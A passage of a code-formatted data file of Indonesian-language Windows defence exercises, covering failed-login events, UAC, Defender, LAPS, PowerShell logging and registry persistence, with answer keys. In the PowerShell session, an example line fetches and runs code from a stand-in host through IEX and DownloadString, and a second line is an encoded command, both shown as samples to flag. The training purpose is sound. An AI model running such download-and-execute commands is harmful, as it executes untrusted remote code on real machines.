          "Isi arti event ini dan pasangannya.",
          [
            {
              label: "Event 4625 berarti",
              terima: ["login gagal", "logon gagal", "gagal login"],
              opsi: ["Login gagal", "Login berhasil", "Komputer restart"],
            },
            {
              label: "Event login berhasil",
              terima: ["4624"],
              placeholder: "angka",
            },
          ],
          "4625 adalah {0}. Pasangannya 4624 adalah login berhasil, dicari setelah rentetan kegagalan.",
          [
            "4625 dan 4624 adalah pasangan gagal dan berhasil.",
            "4625 login gagal, 4624 login berhasil.",
          ],
          "Rentetan 4625 yang diakhiri 4624 dari alamat asing adalah tanda tebakan yang akhirnya berhasil.",
          "Arti event dipahami tim: 4625 gagal, 4624 berhasil."
        ),
        tandai(
          "Baca pola serangan di log",
          "Tandai baris yang menunjukkan serangan tebakan password sedang berjalan.",
          ["Waktu", "Akun", "Sumber", "Hasil"],
          [
            ["02:01", "administrator", "45.90.1.7", "4625 gagal"],
            ["02:01", "admin", "45.90.1.7", "4625 gagal"],
            ["08:30", "sari", "192.168.1.23", "4624 berhasil"],
            ["02:02", "direktur", "45.90.1.7", "4625 gagal"],
            ["08:31", "budi", "192.168.1.24", "4624 berhasil"],
          ],
          [0, 1, 3],
          [
            "Kegagalan beruntun tengah malam dari alamat asing ke banyak akun.",
            "Tiga baris 4625 dari 45.90.1.7 adalah serangannya.",
          ],
          "Pola waktu, sumber, dan banyak akun membedakan serangan dari karyawan lupa password.",
          "Serangan tebakan teridentifikasi dari pola 4625 tengah malam."
        ),
        urut(
          "Tantangan: tanggapi serangan tebakan",
          "Susun urutan respons yang benar.",
          [
            "Periksa apakah ada 4624 berhasil dari alamat penyerang",
            "Blokir alamat penyerang dan batasi RDP hanya dari VPN",
            "Reset password akun yang menjadi sasaran dan wajibkan MFA",
            "Aktifkan penguncian akun setelah kegagalan beruntun dan alert 4625",
          ],
          [
            "Pertama pastikan penyerang belum berhasil masuk.",
            "Cek keberhasilan, blokir jalur, reset sasaran, pasang penguncian dan alert.",
          ],
          "Respons tebakan password dimulai dengan memastikan belum ada yang tembus.",
          "Tidak ada login berhasil dari penyerang, RDP dibatasi VPN, MFA diwajibkan."
        ),
      ],
      "Event 4625 adalah catatan login gagal Windows, saksi utama serangan tebakan password.",
      [
        "4625 gagal, 4624 berhasil",
        "Pola sumber dan waktu membedakan serangan",
        "RDP dibatasi VPN dan MFA diwajibkan",
      ]
    ),
    // UAC
    sesi(
      "Klik Ya yang berbahaya",
      "Karyawan perusahaan jasa di Bandung terbiasa mengklik Ya pada setiap jendela UAC tanpa membaca. Satu klik memasang perangkat lunak jahat.",
      "Kamu bisa menjelaskan UAC dan mengatur hak admin harian dengan benar.",
      [
        pilih(
          "Akar masalahnya",
          "Kenapa klik Ya UAC bisa memasang perangkat lunak jahat di komputer karyawan?",
          [
            [
              "Akun harian karyawan adalah admin lokal, UAC hanya meminta konfirmasi yang selalu disetujui",
              true,
              "Benar. UAC bukan pengganti hak minimal. Akun admin harian membuat malware tinggal meminta izin.",
            ],
            [
              "UAC memang tidak berguna sama sekali",
              false,
              "UAC berguna sebagai batas persetujuan, tetapi runtuh bila pengguna selalu menyetujui dan akunnya admin.",
            ],
            [
              "Antivirus perusahaan yang salah",
              false,
              "Antivirus lapisan lain. Akar masalahnya hak admin harian dan kebiasaan menyetujui.",
            ],
          ],
          [
            "UAC meminta persetujuan, bukan membuktikan programnya aman.",
            "Akun admin harian plus klik Ya otomatis adalah kombinasinya.",
          ],
          "Hak admin harian mengubah UAC dari penjaga menjadi formalitas.",
          "Akar masalah dicatat: akun admin harian dan persetujuan otomatis."
        ),
        isi(
          "Atur hak yang benar",
          "Isi pengaturan akun karyawan yang benar.",
          [
            {
              label: "Akun harian karyawan",
              terima: ["pengguna standar", "standard user", "bukan admin"],
              opsi: ["Pengguna standar", "Admin lokal", "Domain Admin"],
            },
            {
              label: "Memasang perangkat lunak resmi lewat",
              terima: ["admin it", "tim it", "katalog aplikasi resmi"],
              opsi: ["Admin IT atau katalog resmi", "Unduh sendiri dari internet", "USB dari teman"],
            },
          ],
          "Karyawan bekerja sebagai {0}. Pemasangan perangkat lunak lewat {1}.",
          [
            "Pekerjaan harian tidak butuh hak admin.",
            "Pengguna standar untuk harian, pemasangan lewat jalur resmi.",
          ],
          "Tanpa hak admin, malware yang terklik berhenti di batas pengguna standar.",
          "Akun karyawan diturunkan ke pengguna standar, pemasangan lewat katalog resmi."
        ),
        tandai(
          "Tantangan: kenali jendela UAC mencurigakan",
          "Tandai permintaan UAC yang harus ditolak dan dilaporkan.",
          ["Permintaan", "Keterangan"],
          [
            ["Pembaruan Windows resmi", "penerbit Microsoft, terjadwal"],
            ["Program dari folder Unduhan bernama faktur.exe", "penerbit tidak dikenal"],
            ["Katalog aplikasi perusahaan", "penerbit perusahaan, diminta sendiri"],
            ["Jendela UAC muncul sendiri tanpa membuka apa pun", "tidak ada tindakan pengguna sebelumnya"],
          ],
          [1, 3],
          [
            "Penerbit tak dikenal dan permintaan yang muncul sendiri adalah tanda bahaya.",
            "faktur.exe tak dikenal dan UAC yang muncul sendiri harus ditolak.",
          ],
          "Membaca penerbit dan konteks permintaan UAC adalah kebiasaan yang menyelamatkan.",
          "Karyawan dilatih menolak UAC tak dikenal dan melaporkannya."
        ),
      ],
      "UAC adalah batas persetujuan hak admin, efektif hanya bila akun harian bukan admin.",
      [
        "Akun harian adalah pengguna standar",
        "Baca penerbit sebelum menyetujui UAC",
        "Permintaan yang muncul sendiri ditolak",
      ]
    ),
    // Defender
    sesi(
      "Antivirus bawaan yang sering diremehkan",
      "Perusahaan kecil di Yogyakarta mengandalkan Microsoft Defender di semua komputer. Kamu memastikan perlindungannya benar-benar aktif dan terkelola.",
      "Kamu bisa memeriksa dan mengeraskan Defender sebagai pertahanan endpoint.",
      [
        tandai(
          "Periksa keadaan Defender",
          "Tandai baris yang menunjukkan perlindungan Defender melemah.",
          ["Aspek", "Keadaan"],
          [
            ["Perlindungan real-time", "aktif"],
            ["Perlindungan cloud", "nonaktif"],
            ["Definisi ancaman", "terakhir diperbarui 2 bulan lalu"],
            ["Proteksi tamper", "aktif"],
            ["Folder terkendali anti-ransomware", "nonaktif"],
          ],
          [1, 2, 4],
          [
            "Cari yang nonaktif dan yang kedaluwarsa.",
            "Cloud nonaktif, definisi 2 bulan, dan folder terkendali nonaktif adalah pelemahan.",
          ],
          "Defender yang terpasang belum tentu melindungi bila fitur dan definisinya mati.",
          "3 pelemahan Defender ditandai untuk diaktifkan."
        ),
        pilih(
          "Prioritas pengerasan Defender",
          "Satu tindakan pertama yang paling berdampak?",
          [
            [
              "Aktifkan perlindungan cloud, proteksi tamper, dan pastikan definisi selalu terbaru lewat kebijakan terpusat",
              true,
              "Benar. Defender modern kuat bila cloud dan tamper aktif dan definisi segar.",
            ],
            [
              "Pasang tiga antivirus sekaligus agar berlapis",
              false,
              "Antivirus yang bertabrakan membuat komputer lambat dan saling menonaktifkan.",
            ],
            [
              "Matikan Defender dan percaya kehati-hatian karyawan",
              false,
              "Kehati-hatian manusia bukan lapisan yang bisa diandalkan sendirian.",
            ],
          ],
          [
            "Kekuatan Defender ada di cloud dan definisi segar.",
            "Aktifkan fitur intinya secara terpusat.",
          ],
          "Endpoint protection yang terkelola terpusat adalah standar minimal perusahaan.",
          "Defender dikeraskan terpusat: cloud, tamper, definisi segar."
        ),
        isi(
          "Tantangan: ransomware dan folder terkendali",
          "Isi fitur Defender yang melawan ransomware mengenkripsi dokumen karyawan.",
          [
            {
              label: "Fitur pembatas aplikasi mengubah folder dokumen",
              terima: ["controlled folder access", "akses folder terkendali", "folder terkendali"],
              opsi: ["Akses folder terkendali", "Mode pesawat", "Penghemat baterai"],
            },
            {
              label: "Pasangan wajibnya agar data tetap bisa pulih",
              terima: ["backup", "cadangan", "backup teruji"],
              opsi: ["Backup teruji", "Wallpaper baru", "Printer cadangan"],
            },
          ],
          "{0} membatasi aplikasi asing mengubah dokumen, {1} memastikan pemulihan bila tetap kena.",
          [
            "Fitur ini mengizinkan hanya aplikasi tepercaya mengubah folder penting.",
            "Akses folder terkendali plus backup teruji.",
          ],
          "Pertahanan ransomware adalah lapisan: cegah, batasi, dan mampu pulih.",
          "Folder terkendali aktif, backup dokumen teruji pemulihannya."
        ),
      ],
      "Microsoft Defender adalah endpoint protection yang kuat bila fitur intinya aktif dan terkelola.",
      [
        "Cloud, tamper, dan definisi segar adalah intinya",
        "Satu antivirus terkelola, bukan tiga yang bertabrakan",
        "Folder terkendali plus backup melawan ransomware",
      ]
    ),
    // LAPS
    sesi(
      "Password admin lokal yang sama di mana-mana",
      "Semua 200 komputer perusahaan di Bekasi memakai password admin lokal yang sama sejak 2019. Satu komputer bocor, semua terbuka. Kamu menerapkan LAPS.",
      "Kamu bisa menjelaskan LAPS dan manfaat password admin lokal yang unik per komputer.",
      [
        pilih(
          "Risiko password admin lokal seragam",
          "Kenapa password admin lokal yang sama di 200 komputer berbahaya?",
          [
            [
              "Satu komputer terkompromi memberi password untuk masuk sebagai admin ke 199 komputer lain",
              true,
              "Benar. Gerak menyamping menjadi mudah karena satu kunci membuka semua pintu.",
            ],
            [
              "Tidak berbahaya karena passwordnya panjang",
              false,
              "Panjang tidak menolong bila password yang sama tersebar di 200 tempat dan satu bocor.",
            ],
            [
              "Hanya merepotkan saat mengganti password",
              false,
              "Repot mengganti memang ada, tetapi risiko gerak menyamping jauh lebih besar.",
            ],
          ],
          [
            "Penyerang yang masuk satu komputer mencari kunci komputer berikutnya.",
            "Password seragam adalah kunci master yang tidak disengaja.",
          ],
          "Kredensial unik per perangkat memutus gerak menyamping penyerang.",
          "Risiko dinilai: password seragam adalah kunci master 200 komputer."
        ),
        isi(
          "Cara kerja LAPS",
          "Isi cara LAPS menyelesaikan masalah ini.",
          [
            {
              label: "Password admin lokal tiap komputer",
              terima: ["unik dan acak", "unik", "berbeda tiap komputer"],
              opsi: ["Unik dan acak per komputer", "Sama untuk semua", "Nama perusahaan"],
            },
            {
              label: "Password disimpan dan dirotasi oleh",
              terima: ["active directory", "ad", "entra id"],
              opsi: ["Active Directory", "Catatan tempel", "Spreadsheet bersama"],
            },
          ],
          "LAPS membuat password admin lokal {0}, disimpan dan dirotasi otomatis oleh {1}.",
          [
            "Unik per komputer, dikelola terpusat.",
            "Unik dan acak, dikelola Active Directory.",
          ],
          "LAPS memberi keunikan tanpa membebani admin mengingat 200 password.",
          "LAPS diterapkan: password admin lokal unik dan terotasi otomatis."
        ),
        tandai(
          "Tantangan: siapa boleh membaca password LAPS",
          "Tandai baris hak membaca password LAPS yang berbahaya.",
          ["Pihak", "Hak"],
          [
            ["Admin IT senior", "membaca password komputer yang ditangani"],
            ["Semua karyawan", "membaca semua password LAPS"],
            ["Helpdesk", "membaca password komputer dalam cakupannya, tercatat"],
            ["Akun layanan lama", "membaca semua password, tanpa audit"],
          ],
          [1, 3],
          [
            "Password LAPS adalah kunci admin. Siapa yang terlalu luas haknya?",
            "Semua karyawan dan akun layanan lama tanpa audit adalah berbahaya.",
          ],
          "Kunci unik tetap harus dijaga siapa yang boleh mengambilnya.",
          "Hak baca LAPS dibatasi per cakupan dan diaudit."
        ),
      ],
      "LAPS mengelola password admin lokal yang unik, acak, dan terotasi per komputer.",
      [
        "Password seragam adalah kunci master",
        "Unik per komputer memutus gerak menyamping",
        "Hak membaca LAPS dibatasi dan diaudit",
      ]
    ),
    // PowerShell Logging
    sesi(
      "PowerShell yang tidak meninggalkan jejak",
      "Penyerang memakai PowerShell di server Windows perusahaan asuransi Jakarta dan tidak ada catatan perintahnya. Kamu mengaktifkan pencatatan yang benar.",
      "Kamu bisa mengaktifkan logging PowerShell untuk deteksi dan forensik.",
      [
        isi(
          "Pilih logging yang menangkap isi perintah",
          "Isi jenis pencatatan PowerShell untuk tiap kebutuhan.",
          [
            {
              label: "Mencatat isi skrip yang dijalankan",
              terima: ["script block logging", "pencatatan script block"],
              opsi: ["Script Block Logging", "Wallpaper logging", "Printer logging"],
            },
            {
              label: "Mencatat transkrip sesi ke file",
              terima: ["transcription", "pencatatan transkrip", "powershell transcription"],
              opsi: ["PowerShell Transcription", "Mode senyap", "Kompresi log"],
            },
          ],
          "{0} menangkap isi skrip termasuk yang dikaburkan, {1} menyimpan transkrip sesi.",
          [
            "Script block mencatat kode yang benar-benar dieksekusi.",
            "Script Block Logging dan Transcription.",
          ],
          "PowerShell tanpa logging adalah alat penyerang yang senyap. Dengan logging, ia menjadi saksi.",
          "Script Block Logging dan Transcription aktif di server."
        ),
        tandai(
          "Kenali perintah PowerShell berbahaya di log",
          "Tandai baris perintah yang menunjukkan penyalahgunaan.",
          ["Perintah", "Keterangan"],
          [
            ["Get-Service", "melihat daftar layanan"],
            ["IEX (New-Object Net.WebClient).DownloadString('http://asing.example/x')", "mengunduh dan menjalankan kode asing"],
            ["Get-EventLog -LogName Security", "membaca log keamanan"],
            ["powershell -enc aQBmACAAKABpAGUAeAA...", "perintah berkode tersembunyi"],
            ["Restart-Service aplikasi", "me-restart layanan resmi"],
          ],
          [1, 3],
          [
            "Mengunduh lalu menjalankan kode asing dan perintah berkode adalah pola serangan.",
            "DownloadString dengan IEX dan -enc berkode adalah berbahaya.",
          ],
          "Pola unduh-lalu-jalankan adalah tanda tangan klasik serangan PowerShell.",
          "2 perintah berbahaya teridentifikasi dari log PowerShell."
        ),
        pilih(
          "Tantangan: matikan PowerShell saja",
          "Manajemen mengusulkan mematikan PowerShell untuk semua orang. Penilaianmu?",
          [
            [
              "Batasi untuk pengguna biasa, izinkan admin dengan logging penuh dan mode bahasa terbatas",
              true,
              "Benar. PowerShell adalah alat admin yang sah. Kendalikan dan catat, bukan lumpuhkan total.",
            ],
            [
              "Matikan total, admin bisa bekerja tanpa PowerShell",
              false,
              "Admin Windows modern bergantung pada PowerShell. Penyerang pun punya alat lain bila ini dimatikan.",
            ],
            [
              "Biarkan bebas tanpa logging agar admin nyaman",
              false,
              "Kenyamanan tanpa jejak adalah yang membuat insiden kemarin tidak terjelaskan.",
            ],
          ],
          [
            "Alat yang sah dikendalikan, bukan dimusnahkan.",
            "Batasi pengguna biasa, catat admin sepenuhnya.",
          ],
          "Logging mengubah PowerShell dari risiko senyap menjadi sumber deteksi.",
          "PowerShell dibatasi per peran dengan logging penuh."
        ),
      ],
      "PowerShell adalah alat admin sekaligus alat penyerang. Logging membedakannya.",
      [
        "Script Block Logging menangkap isi skrip",
        "Unduh-lalu-jalankan adalah pola serangan",
        "Batasi per peran, catat sepenuhnya",
      ]
    ),
    // Registry
    sesi(
      "Persistensi bersembunyi di registry",
      "Komputer karyawan perusahaan di Depok selalu menjalankan program asing setiap login walau sudah dihapus dari folder Startup. Kamu memeriksa registry.",
      "Kamu bisa menemukan kunci Run registry sebagai tempat persistensi dan menanganinya.",
      [
        tandai(
          "Periksa kunci Run",
          "Tandai baris entri Run yang mencurigakan.",
          ["Entri", "Program", "Keterangan"],
          [
            ["OneDrive", "OneDrive.exe", "aplikasi resmi Microsoft"],
            ["PembaruanSistem", "C:\\Users\\Public\\upd.exe", "nama meniru, dari folder publik"],
            ["Teams", "Teams.exe", "aplikasi resmi"],
            ["x", "C:\\Temp\\a1b2.exe", "nama acak dari folder sementara"],
          ],
          [1, 3],
          [
            "Program resmi berjalan dari folder program, bukan folder publik atau sementara.",
            "upd.exe dari Public dan a1b2.exe dari Temp adalah mencurigakan.",
          ],
          "Kunci Run adalah tempat persistensi klasik: program berjalan tiap login tanpa persetujuan ulang.",
          "2 entri Run mencurigakan ditandai untuk dicabut dan diselidiki."
        ),
        urut(
          "Tangani persistensi registry",
          "Susun urutan penanganan yang benar.",
          [
            "Catat entri Run mencurigakan dan path programnya sebagai bukti",
            "Isolasi komputer dari jaringan",
            "Hapus entri Run dan programnya, pindai menyeluruh dengan Defender",
            "Reset password pengguna dan pantau login berikutnya",
          ],
          [
            "Bukti dulu, isolasi, bersihkan, lalu amankan akun.",
            "Catat, isolasi, hapus dan pindai, reset dan pantau.",
          ],
          "Menghapus entri tanpa menyelidiki programnya meninggalkan akar masalah.",
          "Persistensi dicabut, komputer bersih, akun diamankan."
        ),
        pilih(
          "Tantangan: cegah persistensi berikutnya",
          "Kebijakan pencegahan yang paling berdampak?",
          [
            [
              "Akun pengguna standar, aplikasi hanya dari katalog resmi, dan pemantauan perubahan kunci Run",
              true,
              "Benar. Tanpa hak admin dan dengan pemantauan, persistensi sulit ditanam dan cepat terlihat.",
            ],
            [
              "Larangan membuka registry editor untuk semua orang saja",
              false,
              "Penyerang tidak butuh registry editor, programnya menulis registry langsung.",
            ],
            [
              "Ganti wallpaper tiap minggu",
              false,
              "Tidak berhubungan dengan persistensi.",
            ],
          ],
          [
            "Cegah penanaman dan deteksi perubahan.",
            "Pengguna standar plus pemantauan kunci Run.",
          ],
          "Persistensi dicegah dengan hak minimal dan dideteksi dengan pemantauan.",
          "Pemantauan kunci Run aktif, akun karyawan standar."
        ),
      ],
      "Registry menyimpan konfigurasi Windows dan kunci Run adalah tempat persistensi klasik.",
      [
        "Program dari Public atau Temp di Run itu mencurigakan",
        "Catat bukti sebelum menghapus persistensi",
        "Pengguna standar dan pemantauan mencegah terulang",
      ]
    ),
  ],
}
